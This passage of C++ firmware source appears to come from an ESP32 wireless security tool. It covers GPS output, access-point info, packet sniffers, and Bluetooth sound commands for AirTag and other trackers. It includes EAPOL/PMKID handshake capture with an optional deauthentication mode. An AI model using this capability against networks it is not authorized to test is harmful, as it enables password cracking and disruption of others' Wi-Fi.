          nmea_sentence_t line=buffer->get(i);
          Serial.println(line.sentence);

          #ifdef HAS_SCREEN
            if(lines>0){
              if(line.unparsed){
                if(line.type != "" && line.type != "TXT" && line.type != "GGA" && line.type != "RMC"){
                  int length=line.sentence.length();
                  if(length){
                    #if GPS_NMEA_SCRNWRAP
                      if((((length-1)/STANDARD_FONT_CHAR_LIMIT) + 1)<=lines){
                    #endif
                        display_obj.tft.println(line.sentence);
                        #if GPS_NMEA_SCRNWRAP
                          lines-=((length-1)/STANDARD_FONT_CHAR_LIMIT) + 1;
                        #else
                          lines--;
                        #endif
                    #if GPS_NMEA_SCRNWRAP
                      }
                    #endif
                  }
                }
              }
            }
          #endif
        }
        delete buffer;
      }
    } else {
      static String old_nmea_sentence="";
      String nmea_sentence=gps_obj.getNmeaNotimp();

      if(nmea_sentence != "" && nmea_sentence != old_nmea_sentence){
        old_nmea_sentence=nmea_sentence;
        Serial.println(nmea_sentence);
      }

      #ifdef HAS_SCREEN
        if(lines>0){
          String display_nmea_sentence=gps_obj.getNmeaNotparsed();
          int length=display_nmea_sentence.length();
          if(length)
            #if GPS_NMEA_SCRNWRAP
              if((((length-1)/STANDARD_FONT_CHAR_LIMIT) + 1)<=lines)
            #endif
                display_obj.tft.println(display_nmea_sentence);
        }
      #endif
    }

    #ifdef HAS_SCREEN
      display_obj.tft.println(gxgga);
      display_obj.tft.println(gxrmc);
      #if GPS_NMEA_SCRNWRAP
        display_obj.tft.setTextWrap(false);
      #endif
    #endif

    gps_obj.sendSentence(Serial, gxgga.c_str());
    gps_obj.sendSentence(Serial, gxrmc.c_str());

  #endif
}

void WiFiScan::RunAPInfo(uint16_t index, bool do_display) {
  #ifdef HAS_SCREEN
    if (do_display) {
      display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 2) + CHAR_WIDTH + KEY_H);
      display_obj.tft.setTextSize(1);
      display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
    }
  #endif

  AccessPoint access_point = access_points->get(index);

  Serial.println("   ESSID: " + (String)access_point.essid);
  Serial.println("   BSSID: " + (String)macToString(access_point.bssid));
  Serial.println(" Channel: " + (String)access_point.channel);
  Serial.println("    RSSI: " + (String)access_point.rssi);
  Serial.println("  Frames: " + (String)access_point.packets);
  Serial.println("Stations: " + (String)access_point.stations->size());
  Serial.println("   Brand: " + (String)access_point.man);
  Serial.print(F("Complete EAPOL: "));
  if (this->getCompleteEapol(index) > 0)
    Serial.println(F("TRUE"));
  else
    Serial.println(F("FALSE"));
  
  uint8_t sec = access_point.sec;
  //bool wps = access_points->get(index).wps;

  Serial.print(F("Security: "));
  switch (sec) {
    case WIFI_SECURITY_OPEN:             Serial.println(F("Open")); break;
    case WIFI_SECURITY_WEP:              Serial.println(F("WEP")); break;
    case WIFI_SECURITY_WPA:              Serial.println(F("WPA")); break;
    case WIFI_SECURITY_WPA2:             Serial.println(F("WPA2")); break;
    case WIFI_SECURITY_WPA3:             Serial.println(F("WPA3")); break;
    case WIFI_SECURITY_WPA_WPA2_MIXED:   Serial.println(F("WPA/WPA2 Mixed")); break;
    case WIFI_SECURITY_WPA2_ENTERPRISE:  Serial.println(F("WPA2 Enterprise")); break;
    case WIFI_SECURITY_WPA3_ENTERPRISE:  Serial.println(F("WPA3 Enterprise")); break;
    case WIFI_SECURITY_WAPI:             Serial.println(F("WAPI")); break;
    default:                             Serial.println(F("Unknown")); break;
  }

  #ifdef HAS_SCREEN
    if (do_display) {
      display_obj.tft.println("   ESSID: " + screenName(access_point.essid));
      display_obj.tft.println("   BSSID: " + screenMac(macToString(access_point.bssid)));
      display_obj.tft.println(" Channel: " + (String)access_point.channel);
      display_obj.tft.println("    RSSI: " + (String)access_point.rssi);
      display_obj.tft.println("  Frames: " + (String)access_point.packets);
      display_obj.tft.println("Stations: " + (String)access_point.stations->size());
      display_obj.tft.println("   Brand: " + (String)access_point.man);
      display_obj.tft.print(F("Complete EAPOL: "));
      if (this->getCompleteEapol(index) > 0)
        display_obj.tft.println(F("TRUE"));
      else
        display_obj.tft.println(F("FALSE"));

      display_obj.tft.print("Security: ");
      switch (sec) {
        case WIFI_SECURITY_OPEN:             display_obj.tft.println(F("Open")); break;
        case WIFI_SECURITY_WEP:              display_obj.tft.println(F("WEP")); break;
        case WIFI_SECURITY_WPA:              display_obj.tft.println(F("WPA")); break;
        case WIFI_SECURITY_WPA2:             display_obj.tft.println(F("WPA2")); break;
        case WIFI_SECURITY_WPA3:             display_obj.tft.println(F("WPA3")); break;
        case WIFI_SECURITY_WPA_WPA2_MIXED:   display_obj.tft.println(F("WPA/WPA2 Mixed")); break;
        case WIFI_SECURITY_WPA2_ENTERPRISE:  display_obj.tft.println(F("WPA2 Enterprise")); break;
        case WIFI_SECURITY_WPA3_ENTERPRISE:  display_obj.tft.println(F("WPA3 Enterprise")); break;
        case WIFI_SECURITY_WAPI:             display_obj.tft.println(F("WAPI")); break;
        default:                             display_obj.tft.println(F("Unknown")); break;
      }
    }
  #endif
}

void WiFiScan::RunInfo() {
  uint8_t sta_mac[6];
  uint8_t ap_mac[6];

  this->getMAC(true, sta_mac);
  this->getMAC(false, ap_mac);
  const esp_partition_t* running_partition = esp_ota_get_running_partition();
  const String app_partition = running_partition ? String(running_partition->label) : String("unknown");

  #ifdef HAS_SCREEN
    display_obj.tft.setTextWrap(false);
    display_obj.tft.setFreeFont(NULL);
    display_obj.tft.setCursor(0, SCREEN_HEIGHT / 3);
    display_obj.tft.setTextSize(1);
    display_obj.tft.setTextColor(TFT_CYAN);
    display_obj.tft.println(text_table4[20]);
    display_obj.tft.println(text_table4[21] + display_obj.version_number);
    display_obj.tft.println("Hardware: " + (String)HARDWARE_NAME);
    display_obj.tft.println("FCC ID: " + (String)FCC_ID);
    display_obj.tft.println("App partition: " + app_partition);
    display_obj.tft.println(text_table4[22] + (String)esp_get_idf_version());
  #endif

  Serial.println(text_table4[20]);
  Serial.println(text_table4[21] + (String)MARAUDER_VERSION);
  Serial.println("Hardware: " + (String)HARDWARE_NAME);
  Serial.println("FCC ID: " + (String)FCC_ID);
  Serial.println("App partition: " + app_partition);
  Serial.println(text_table4[22] + (String)esp_get_idf_version());

  if (this->wsl_bypass_enabled) {
    #ifdef HAS_SCREEN
      display_obj.tft.println(text_table4[23]);
    #endif
    Serial.println(text_table4[23]);
  }
  else {
    #ifdef HAS_SCREEN
      display_obj.tft.println(text_table4[24]);
    #endif
    Serial.println(text_table4[24]);
  }

  #ifdef HAS_SCREEN
    display_obj.tft.println(text_table4[25] + screenMac(macToString(sta_mac)));
    display_obj.tft.println(text_table4[26] + screenMac(macToString(ap_mac)));
  #endif
  Serial.println(text_table4[25] + macToString(sta_mac));
  Serial.println(text_table4[26] + macToString(ap_mac));

  #if defined(HAS_SD)
    if (sd_obj.supported) {
      #ifdef HAS_SCREEN
        display_obj.tft.println(text_table4[28]);
        display_obj.tft.print(text_table4[29]);
        display_obj.tft.print(sd_obj.card_sz);
        display_obj.tft.println("MB");
      #endif
      Serial.println(text_table4[28]);
      Serial.print(text_table4[29]);
      Serial.print(sd_obj.card_sz);
      Serial.println("MB");
    } else {
      #ifdef HAS_SCREEN
        display_obj.tft.println(text_table4[30]);
        display_obj.tft.println(text_table4[31]);
      #endif
      Serial.println(text_table4[30]);
      Serial.println(text_table4[31]);
    }
  #endif

  #ifdef HAS_BATTERY
    battery_obj.battery_level = battery_obj.getBatteryLevel();
    if (battery_obj.i2c_supported) {
      #ifdef HAS_SCREEN
        display_obj.tft.println(text_table4[32]);
        display_obj.tft.println(text_table4[33] + (String)battery_obj.battery_level + "%");
      #endif
      Serial.println(text_table4[32]);
      Serial.println(text_table4[33] + (String)battery_obj.battery_level + "%");
    }
    else {
      #ifdef HAS_SCREEN
        display_obj.tft.println(text_table4[34]);
      #endif
      Serial.println(text_table4[34]);
    }
  #endif  // HAS_BATTERY
  
  if (this->wifi_connected)
      showNetworkInfo();

  //#ifdef HAS_SCREEN
  //  display_obj.tft.println(text_table4[35] + (String)temp_obj.current_temp + " C");
  //#endif
}

bool WiFiScan::setStationSelected(uint16_t index, bool selected) {
  if (stations == nullptr || index >= stations->size())
    return false;

  Station station = stations->get(index);
  station.selected = selected;
  stations->set(index, station);

  if (access_points != nullptr) {
    const int ap_index = associatedApToSelect(selected, station.ap, access_points->size());
    if (ap_index >= 0) {
      AccessPoint access_point = access_points->get(ap_index);
      access_point.selected = true;
      access_points->set(ap_index, access_point);
    }
  }

  return true;
}

void WiFiScan::RunPacketMonitor(uint8_t scan_mode, uint16_t color) {
  this->setLEDMode(MODE_SNIFF);
  /*#ifdef HAS_FLIPPER_LED
    flipper_led.sniffLED();
  #elif defined(XIAO_ESP32_S3)
    xiao_led.sniffLED();
  #elif defined(MARAUDER_M5STICKC)
    stickc_led.sniffLED();
  #else
    led_obj.setMode(MODE_SNIFF);
  #endif*/

  if (scan_mode == WIFI_SCAN_PACKET_RATE)
    startPcap("packet_rate");

  if (scan_mode == WIFI_PACKET_MONITOR)
    startPcap("packet_monitor");

  // GCOVR_EXCL_START -- Packet Monitor presentation requires a hardware TFT.
  #if defined(HAS_SCREEN) && (defined(HAS_ILI9341) || \
      (defined(MARAUDER_MINI_V3) && !defined(DUAL_MINI_C5)) || \
      defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV))
    if (scan_mode == WIFI_PACKET_MONITOR)
      this->resetPacketMonitorGraph();
  #endif

  #if (defined(MARAUDER_MINI_V3) && !defined(DUAL_MINI_C5)) || \
      defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV)
    if (scan_mode == WIFI_PACKET_MONITOR) {
      display_obj.init();
      display_obj.tft.setRotation(SCREEN_ORIENTATION);
      display_obj.tft.fillScreen(TFT_BLACK);
      display_obj.tft.setFreeFont(NULL);
      display_obj.tft.setTextSize(1);
      this->drawPacketMonitorControls();
      this->drawPacketMonitorGraphs();
    }
    else {
      this->setupScanDisplayArea(TFT_WHITE, color);
      this->prepareScanStage(TFT_GREEN, TFT_BLACK);
    }
  #elif defined(HAS_ILI9341)
    if ((scan_mode != WIFI_SCAN_PACKET_RATE) &&
        (scan_mode != WIFI_SCAN_CHAN_ANALYZER) &&
        (scan_mode != WIFI_SCAN_CHAN_ACT)) {
      #ifdef HAS_SCREEN
        display_obj.init();
        display_obj.tft.setRotation(SCREEN_ORIENTATION);
        display_obj.tft.fillScreen(TFT_BLACK);
      #endif
    
      #ifdef HAS_SCREEN
        #ifndef HAS_CYD_TOUCH
          display_obj.setCalData(false);
        #else
          //display_obj.touchscreen.setRotation(SCREEN_ORIENTATION);
        #endif
      
        //display_obj.tft.setFreeFont(1);
        display_obj.tft.setFreeFont(NULL);
        display_obj.tft.setTextSize(1);
        delay(10);
      
        this->drawPacketMonitorControls();
        this->drawPacketMonitorGraphs();
      #endif
    }
    else {
      this->setupScanDisplayArea(TFT_WHITE, color);
      #ifdef HAS_FULL_SCREEN
        display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
        if (scan_mode == WIFI_PACKET_MONITOR)
          display_obj.tft.drawCentreString(text_table1[45],SCREEN_WIDTH / 2,16,2);
        else if (scan_mode == WIFI_SCAN_CHAN_ANALYZER) {
          display_obj.tft.setTextColor(TFT_BLACK, color);
          display_obj.tft.drawCentreString("Channel Analyzer", SCREEN_WIDTH / 2, 16, 2);
        }
        else if (scan_mode == WIFI_SCAN_CHAN_ACT) {
          display_obj.tft.setTextColor(TFT_BLACK, color);
          display_obj.tft.drawCentreString("Channel Summary", SCREEN_WIDTH / 2, 16, 2);
          this->drawChannelLine();
        }
        else if (scan_mode == WIFI_SCAN_PACKET_RATE) {
          display_obj.tft.drawCentreString("Packet Rate", SCREEN_WIDTH / 2, 16, 2);
        }
      #endif

      // Setup up portrait analyzer buttons
      display_obj.tft.setFreeFont(NULL);
      display_obj.tft.setTextSize(1);
      display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
      //display_obj.setupScrollArea(display_obj.TOP_FIXED_AREA_2, BOT_FIXED_AREA);
      display_obj.tftDrawChannelScaleButtons(set_channel, false);
      display_obj.tftDrawExitScaleButtons(false);
    }
  #else // Non touch
    #ifdef HAS_SCREEN
      this->setupScanDisplayArea(TFT_WHITE, color);
      #ifdef HAS_FULL_SCREEN
        display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
        if (scan_mode == WIFI_PACKET_MONITOR)
          display_obj.tft.drawCentreString(text_table1[45],SCREEN_WIDTH / 2,16,2);
        else if (scan_mode == WIFI_SCAN_CHAN_ANALYZER)
          display_obj.tft.drawCentreString("Channel Analyzer", SCREEN_WIDTH / 2, 16, 2);
        else if (scan_mode == WIFI_SCAN_CHAN_ACT) {
          display_obj.tft.drawCentreString("Channel Summary", SCREEN_WIDTH / 2, 16, 2);
          this->drawChannelLine();
        }
        else if (scan_mode == WIFI_SCAN_PACKET_RATE)
          display_obj.tft.drawCentreString("Packet Rate", SCREEN_WIDTH / 2, 16, 2);
      #else
        if (scan_mode == WIFI_SCAN_CHAN_ACT) {
          this->drawChannelLine();
        }
      #endif
      this->prepareScanStage(TFT_GREEN, TFT_BLACK);
    #endif
  #endif
  // GCOVR_EXCL_STOP

  //Serial.println(F("Running packet scan..."));
  esp_wifi_init(&cfg2);
  #ifdef HAS_IDF_3
    esp_wifi_set_country(&country);
    esp_event_loop_create_default();
  #endif
  this->setWiFiMode(WIFI_MODE_NULL, wifiSnifferCallback);
  /*esp_wifi_set_storage(WIFI_STORAGE_RAM);
  esp_wifi_set_mode(WIFI_MODE_NULL);
  esp_wifi_start();
  this->setMac();
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&wifiSnifferCallback);*/
  #ifdef HAS_DUAL_BAND
    dual_band_channel_index = 0;
    set_channel = dual_band_channels[0];
  #endif
  this->changeChannel(this->set_channel);
  //esp_wifi_set_channel(set_channel, WIFI_SECOND_CHAN_NONE);
  this->wifi_initialized = true;
  uint32_t initTime = millis();
}

void WiFiScan::RunEapolScan(uint8_t scan_mode, uint16_t color) {
  this->setLEDMode(MODE_SNIFF);
  /*#ifdef HAS_FLIPPER_LED
    flipper_led.sniffLED();
  #elif defined(XIAO_ESP32_S3)
    xiao_led.sniffLED();
  #elif defined(MARAUDER_M5STICKC)
    stickc_led.sniffLED();
  #else
    led_obj.setMode(MODE_SNIFF);
  #endif*/

  // Explicit active PMKID scan modes must win over the persistent ForcePMKID
  // preference. Previously sniffpmkid -d selected an active mode here, but this
  // assignment discarded that request whenever ForcePMKID was disabled.
  this->send_deauth = (scan_mode == WIFI_SCAN_ACTIVE_EAPOL) ||
                      (scan_mode == WIFI_SCAN_ACTIVE_LIST_EAPOL) ||
                      settings_obj.loadSetting<bool>(text_table4[5]);
  
  num_eapol = 0;

  /*#ifdef HAS_ILI9341
    #ifdef HAS_SCREEN
      display_obj.init();
      display_obj.tft.setRotation(1);
      display_obj.tft.fillScreen(TFT_BLACK);
    #endif
  
    startPcap("eapol");
  
    #ifdef HAS_SCREEN
      #ifndef HAS_CYD_TOUCH
        display_obj.setCalData(true);
      #else
        //display_obj.touchscreen.setRotation(1);
      #endif
    
      display_obj.tft.setFreeFont(NULL);
      display_obj.tft.setTextSize(1);
      display_obj.tft.fillRect(127, 0, 193, 28, TFT_BLACK); // Buttons
      display_obj.tft.fillRect(12, 0, 90, 32, TFT_BLACK); // color key
    
      delay(10);
    
      display_obj.tftDrawGraphObjects(x_scale); //draw graph objects
      display_obj.tftDrawEapolColorKey(this->filterActive());
      display_obj.tftDrawChannelScaleButtons(set_channel);
      display_obj.tftDrawExitScaleButtons();
    #endif
  #else*/
    startPcap("eapol");
    
    #ifdef HAS_SCREEN
      this->setupScanDisplayArea(TFT_WHITE, color);
      #ifdef HAS_FULL_SCREEN
        display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
        display_obj.tft.drawCentreString("EAPOL Sniff",SCREEN_WIDTH / 2,16,2);
      #endif
      display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
      display_obj.tftDrawChannelScaleButtons(set_channel, false);
      display_obj.tftDrawExitScaleButtons(false);
      display_obj.tftDrawChanHopButton(false, settings_obj.loadSetting<bool>("ChanHop"));
    #endif
//  #endif

  esp_wifi_init(&cfg);
  #ifdef HAS_IDF_3
    esp_wifi_set_country(&country);
    esp_event_loop_create_default();
  #endif
  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  esp_wifi_set_mode(WIFI_MODE_AP);

  this->throwThatShitInACircle();

  esp_wifi_start();
  this->setMac();
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&eapolSnifferCallback);
  this->changeChannel(this->set_channel);
  this->wifi_initialized = true;
  initTime = millis();
}

// Pineapple
void WiFiScan::RunPineScan(uint8_t scan_mode, uint16_t color) {
  this->clearList(CLEAR_PINE);

  startPcap("pinescan");

  this->setLEDMode(MODE_SNIFF);
  /*#ifdef HAS_FLIPPER_LED
    flipper_led.sniffLED();
  #elif defined(XIAO_ESP32_S3)
    xiao_led.sniffLED();
  #elif defined(MARAUDER_M5STICKC)
    stickc_led.sniffLED();
  #else
    led_obj.setMode(MODE_SNIFF);
  #endif*/
  
  #ifdef HAS_SCREEN
    this->setupScanDisplayArea(TFT_BLACK, color);
    #ifdef HAS_FULL_SCREEN
      display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
      display_obj.tft.drawCentreString(text_table4[48],SCREEN_WIDTH / 2,16,2);
    #endif
    this->prepareScanStage(TFT_RED, TFT_BLACK);
  #endif
  
  esp_wifi_init(&cfg2);
  #ifdef HAS_IDF_3
    esp_wifi_set_country(&country);
    esp_event_loop_create_default();
  #endif
  this->setWiFiMode(WIFI_MODE_NULL, pineScanSnifferCallback);
  /*esp_wifi_set_storage(WIFI_STORAGE_RAM);
  esp_wifi_set_mode(WIFI_MODE_NULL);
  esp_wifi_start();
  this->setMac();
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&pineScanSnifferCallback);*/
  this->changeChannel(this->set_channel);
  //esp_wifi_set_channel(set_channel, WIFI_SECOND_CHAN_NONE);
  this->wifi_initialized = true;
  initTime = millis();
}

// MultiSSID
void WiFiScan::RunMultiSSIDScan(uint8_t scan_mode, uint16_t color) {
  this->clearList(CLEAR_MULTI);

  startPcap("multissid");

  this->setLEDMode(MODE_SNIFF);
  
  #ifdef HAS_SCREEN
    this->setupScanDisplayArea(TFT_BLACK, color);
    #ifdef HAS_FULL_SCREEN
      display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
      display_obj.tft.drawCentreString(text_table4[49],SCREEN_WIDTH / 2,16,2);
    #endif
    this->prepareScanStage(TFT_BLUE, TFT_BLACK);
  #endif
  
  esp_wifi_init(&cfg2);
  #ifdef HAS_IDF_3
    esp_wifi_set_country(&country);
    esp_event_loop_create_default();
  #endif
  this->setWiFiMode(WIFI_MODE_NULL, multiSSIDSnifferCallback);
  this->changeChannel(this->set_channel);
  this->wifi_initialized = true;
  initTime = millis();
}

void WiFiScan::RunPwnScan(uint8_t scan_mode, uint16_t color) {
  startPcap("pwnagotchi");

  this->setLEDMode(MODE_SNIFF);

  #ifdef HAS_SCREEN
    this->setupScanDisplayArea(TFT_WHITE, color);
    #ifdef HAS_FULL_SCREEN
      display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
      display_obj.tft.drawCentreString(text_table4[37],SCREEN_WIDTH / 2,16,2);
    #endif
    this->prepareScanStage(TFT_GREEN, TFT_BLACK);
  #endif
  
  esp_wifi_init(&cfg2);
  #ifdef HAS_IDF_3
    esp_wifi_set_country(&country);
    esp_event_loop_create_default();
  #endif
  this->setWiFiMode(WIFI_MODE_NULL, beaconSnifferCallback);
  this->changeChannel(this->set_channel);
  this->wifi_initialized = true;
  initTime = millis();
}

#ifdef HAS_NIMBLE_2

void WiFiScan::releaseNimbleClient() {
  if (nimbleClient == nullptr)
    return;

  if (nimbleClient->isConnected()) {
    nimbleClient->disconnect();

    // deleteClient() defers deletion for connected clients until the
    // disconnect callback runs. Keep the host alive until that can happen.
    uint32_t wait_start = millis();
    while (nimbleClient->isConnected() && ((millis() - wait_start) < 2000))
      delay(10);

    if (nimbleClient->isConnected())
      Serial.println("NimBLE client disconnect timed out");
  }

  if (!NimBLEDevice::deleteClient(nimbleClient))
    Serial.println("NimBLE client deletion was deferred");

  nimbleClient = nullptr;
}

void WiFiScan::createNimbleClient() {
  NimBLEDevice::init("Tracker-Client");

  /*
    * Do not proactively require bonding, MITM, or Secure Connections.
    */
  NimBLEDevice::setSecurityAuth(
    false,
    false,
    false
  );

  // Releasing before replacement prevents orphaning a fixed client-pool slot.
  this->releaseNimbleClient();

  nimbleClient = NimBLEDevice::getDisconnectedClient();
  if (nimbleClient == nullptr)
    nimbleClient = NimBLEDevice::createClient();

  if (nimbleClient == nullptr)
    Serial.println("NimBLE client pool exhausted");
}

int WiFiScan::connectAndProcessTracker(NimBLEAddress& address) {
  //const NimBLEAddress address(targ_addr, addr_type);
  bool has_services = false;

  this->createNimbleClient();

  if (nimbleClient == nullptr) {
    NimBLEDevice::deleteClient(nimbleClient);
    nimbleClient = nullptr;

    NimBLEDevice::deinit(true);

    this->createNimbleClient();

    if (nimbleClient == nullptr) {
      Serial.printf("Failed to create NimBLE client\n");

      return -2;
    }
  }

  Serial.println(address.toString().c_str());

  nimbleClient->setConnectTimeout(15000);

  if (!nimbleClient->connect(address, true, false, true)) {
    Serial.printf("Connection failed; error=%d\n", nimbleClient->getLastError());

    Serial.printf(
      "connected=%d lastError=%d\n",
      nimbleClient->isConnected(),
      nimbleClient->getLastError()
    );
     
    //return -1;
  }

  bool hasAirTagService = false;
  bool hasFmnaService   = false;
  bool hasDultService   = false;
  bool hasAirTagSoundCharacteristic = false;
  bool hasFmnaSoundCharacteristic   = false;
  bool hasDultSoundCharacteristic   = false;

  // Get services
  const auto& services = nimbleClient->getServices(true);

  for (NimBLERemoteService* service : services) {
    if (service == nullptr || !nimbleClient->isConnected()) {
      break;
    }

    const NimBLEUUID serviceUuid = service->getUUID();

    has_services = true;

    if (serviceUuid.equals(AIRTAG_SERVICE_UUID)) {

      hasAirTagService = true;

      Serial.println("Original AirTag sound service");
    }

    if (serviceUuid.equals(FMNA_SERVICE_UUID)) {

      hasFmnaService = true;

      Serial.println("FMNA / FD44 service");
    }

    if (serviceUuid.equals(DULT_SERVICE_UUID)) {

      hasDultService = true;

      Serial.println("DULT service");
    }

    const auto& characteristics = service->getCharacteristics(true);

    for (NimBLERemoteCharacteristic* characteristic : characteristics) {
      if (characteristic == nullptr || !nimbleClient->isConnected()) {
        break;
      }

      const NimBLEUUID characteristicUuid = characteristic->getUUID();

      if (serviceUuid.equals(AIRTAG_SERVICE_UUID) && characteristicUuid.equals(AIRTAG_CHARACTERISTIC_UUID)) {
        hasAirTagSoundCharacteristic = true;

        Serial.println("AirTag unauthorized-sound characteristic");
      }

      if (
        serviceUuid.equals(FMNA_SERVICE_UUID) && characteristicUuid.equals(FMNA_SOUND_CHARACTERISTIC_UUID)) {
        hasFmnaSoundCharacteristic = true;

        Serial.println("FMNA sound characteristic");
      }

      if (serviceUuid.equals(DULT_SERVICE_UUID) && characteristicUuid.equals(DULT_SOUND_CHARACTERISTIC_UUID)) {
        hasDultSoundCharacteristic = true;

        Serial.println("DULT sound characteristic");
      }
    }
  }

  if ((hasAirTagService) && (hasAirTagSoundCharacteristic))
    return IS_AIRTAG;
  else if ((hasFmnaService) && (hasFmnaSoundCharacteristic))
    return IS_FMNA;
  else if ((hasDultService) && (hasDultSoundCharacteristic))
    return IS_DULT;
  
  if (has_services)
    return -3;

  return -1;
}

void WiFiScan::trackerNotifyCallback(NimBLERemoteCharacteristic* characteristic, uint8_t* data, size_t length, bool isNotify) {
  Serial.printf(
    "%s from %s, length=%u: ",
    isNotify ? "Notification" : "Indication",
    characteristic != nullptr
        ? characteristic->getUUID().toString().c_str()
        : "unknown",
    static_cast<unsigned>(length)
  );

  for (size_t i = 0; i < length; ++i) {
    Serial.printf("%02X ", data[i]);
  }

  Serial.println();
  
  if (length >= 2 && data[0] == 0x02 && data[1] == 0x03)
    Serial.printf("DULT Sound_Completed received\n");
}

bool WiFiScan::enableTrackerResponses(NimBLERemoteCharacteristic* characteristic) {
  if (characteristic == nullptr) {
    return false;
  }

  if (characteristic->canIndicate()) {
    Serial.println("Enabling indications");

    if (!characteristic->subscribe(false, trackerNotifyCallback, true)) {
      Serial.println("Failed to enable indications");

      return false;
    }

    return true;
  }

  if (characteristic->canNotify()) {
    Serial.println("Enabling notifications");

    if (!characteristic->subscribe(true, trackerNotifyCallback, true)) {
      Serial.println("Failed to enable notifications");

      return false;
    }

    return true;
  }

  Serial.println("Characteristic does not advertise NOTIFY or INDICATE");

  return false;
}

bool WiFiScan::sendDultSoundCommand(NimBLEClient* currentClient) {
  if (currentClient == nullptr || !currentClient->isConnected()) {
    Serial.println("DULT client is not connected");

    return false;
  }

  NimBLERemoteService* service = currentClient->getService(DULT_SERVICE_UUID);

  if (service == nullptr) {
    Serial.println(" DULT service unavailable");

    return false;
  }

  NimBLERemoteCharacteristic* characteristic = service->getCharacteristic(DULT_SOUND_CHARACTERISTIC_UUID);

  if (characteristic == nullptr) {
    Serial.println("DULT non-owner characteristic unavailable");

    return false;
  }

  if (!characteristic->canWrite()) {
    Serial.println("DULT characteristic does not advertise WRITE");

    return false;
  }

  if (!enableTrackerResponses(characteristic)) {
    Serial.println("Could not enable DULT responses");

    return false;
  }

  Serial.println("Writing DULT Sound_Start 0x0300: 00 03");

  const bool written = characteristic->writeValue(DULT_START_SOUND_COMMAND, sizeof(DULT_START_SOUND_COMMAND), true);

  if (!written) {
    Serial.println("DULT Sound_Start write failed");

    return false;
  }

  Serial.printf("DULT Sound_Start write acknowledged");


  const uint32_t responseTimeoutAt = millis() + 3000;

  while (currentClient->isConnected() && static_cast<int32_t>(responseTimeoutAt - millis()) > 0)
    delay(10);

  return true;
}

bool WiFiScan::sendFmnaSoundCommand(NimBLEClient* currentClient) {
  if (currentClient == nullptr || !currentClient->isConnected()) {

    Serial.println("FMNA client is not connected");

    return false;
  }

  NimBLERemoteService* service = currentClient->getService(FMNA_SERVICE_UUID);

  if (service == nullptr) {
    Serial.println("FMNA FD44 service unavailable\n");

    return false;
  }

  NimBLERemoteCharacteristic* characteristic = service->getCharacteristic(FMNA_SOUND_CHARACTERISTIC_UUID);

  if (characteristic == nullptr) {
    Serial.println("FMNA sound characteristic unavailable");

    return false;
  }

  if (!characteristic->canWrite()) {
    Serial.println("FMNA characteristic does not advertise WRITE");

    return false;
  }

  if (!enableTrackerResponses(characteristic)) {
    Serial.println("Could not enable FMNA responses");

    return false;
  }

  Serial.println("Writing FMNA Sound Start: 01 00 03");

  const bool written = characteristic->writeValue(FMNA_START_SOUND_COMMAND, sizeof(FMNA_START_SOUND_COMMAND), true);

  if (!written) {
    Serial.printf("FMNA sound write failed; clientError");

    return false;
  }

  Serial.println("FMNA Sound Start write acknowledged");

  const uint32_t timeoutAt = millis() + 2000;

  // Wait for some
  while (currentClient->isConnected() && static_cast<int32_t>(timeoutAt - millis()) > 0)
    delay(10);

  return true;
}

bool WiFiScan::sendAirtagSoundCommand(NimBLEClient* currentClient) {
  if (currentClient == nullptr || !currentClient->isConnected())
    return false;

  NimBLERemoteService* service = currentClient->getService(AIRTAG_SERVICE_UUID);

  if (service == nullptr) {
    Serial.println("AirTag service unavailable");

    return false;
  }

  NimBLERemoteCharacteristic* characteristic = service->getCharacteristic(AIRTAG_CHARACTERISTIC_UUID);

  if (characteristic == nullptr) {
    Serial.println("AirTag sound characteristic unavailable");

    return false;
  }

  if (!characteristic->canWrite()) {
    Serial.println("AirTag sound characteristic does not advertise WRITE");

    return false;
  }

  if (!currentClient->isConnected()) {
    Serial.println("Airtag dropped connection before send");
    return false;
  }

  Serial.println("Submitting AirTag unauthorized-sound command...");

  const bool writeReturnedSuccess = characteristic->writeValue(&AIRTAG_BEEP_COMMAND, sizeof(AIRTAG_BEEP_COMMAND), true);

  if (writeReturnedSuccess) {
    Serial.println("AirTag write acknowledged normally");

    return true;
  }

  Serial.println("AirTag sound command failed");

  return false;
}

bool WiFiScan::backendFindMySound(NimBLEAddress& address, bool gui) {
  bool send_success = false;

  int device_type = this->connectAndProcessTracker(address);

  if (device_type >= 0) {
    Serial.println("Connected to " + String(address.toString().c_str()));
    #ifdef HAS_SCREEN
    if (gui) {
      display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
      display_obj.tft.println("Connected");
      display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
    }
    #endif

    if (device_type == IS_AIRTAG) {
      #ifdef HAS_SCREEN
      if (gui)
        display_obj.tft.println("Type: Airtag");
      #endif
      send_success = this->sendAirtagSoundCommand(nimbleClient);
      if (send_success) {
        #ifdef HAS_SCREEN
        if (gui) {
          display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
          display_obj.tft.println("Command sent");
          display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
        }
        #endif
      } else {
        #ifdef HAS_SCREEN
        if (gui) {
          display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
          display_obj.tft.println("Failed to send AT cmd");
          display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
        }
        #endif
      }
    }
    else if (device_type == IS_FMNA) {
      #ifdef HAS_SCREEN
      if (gui)
        display_obj.tft.println("Type: FMNA");
      #endif
      send_success = this->sendFmnaSoundCommand(nimbleClient);
